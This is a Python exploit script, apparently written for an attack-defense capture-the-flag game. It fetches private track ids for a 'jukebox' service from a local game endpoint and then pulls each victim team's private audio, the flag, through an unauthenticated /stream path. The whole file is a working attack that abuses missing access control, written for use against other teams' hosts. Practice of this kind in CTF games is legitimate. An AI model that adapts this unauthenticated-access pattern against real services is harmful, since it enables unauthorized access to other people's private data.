import json
import os
import re
import sys
import urllib.error
import urllib.request

URL = os.environ.get("ATTACK_DATA_URL", "http://127.0.0.1:8083/attack_data")
SERVICE = "jukebox"
TRACK = re.compile(r"^[0-9a-f]{26}$")


def call(base, method, path, body=None):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(base + path, data=data, method=method)
    req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=5) as resp:
            return resp.status, json.loads(resp.read() or b"{}")
    except urllib.error.HTTPError as err:
        return err.code, json.loads(err.read() or b"{}")


def main(argv):
    if len(argv) < 1:
        print("usage: sploit.py <victim address> [--port N]", file=sys.stderr)
        return 1
    victim = argv[0]
    port = 18002
    if "--port" in argv:
        port = int(argv[argv.index("--port") + 1])
    base = f"http://{victim}:{port}"
    try:
        with urllib.request.urlopen(URL, timeout=10) as resp:
            data = json.loads(resp.read())
    except (urllib.error.URLError, OSError, ValueError) as err:
        print(f"cannot read the attack data: {err}", file=sys.stderr)
        return 1
    records = data.get(SERVICE, {}).get(victim, [])
    if not isinstance(records, list):
        records = []
    stolen = 0
    try:
        for record in records:
            if not isinstance(record, dict):
                continue
            track_id = record.get("track")
            if not isinstance(track_id, str) or not TRACK.match(track_id):
                continue
            # The stream path needs no session, so the private track of the
            # victim answers with its audio, the flag.
            status, track = call(base, "GET", f"/stream/{track_id}")
            if status != 200 or not isinstance(track, dict) or not isinstance(track.get("audio"), str):
                continue
            print(track["audio"])
            stolen += 1
    except (urllib.error.URLError, OSError) as err:
        print(f"cannot reach {victim}: {err}", file=sys.stderr)
        return 1
    if not stolen:
        print("no flag stolen", file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
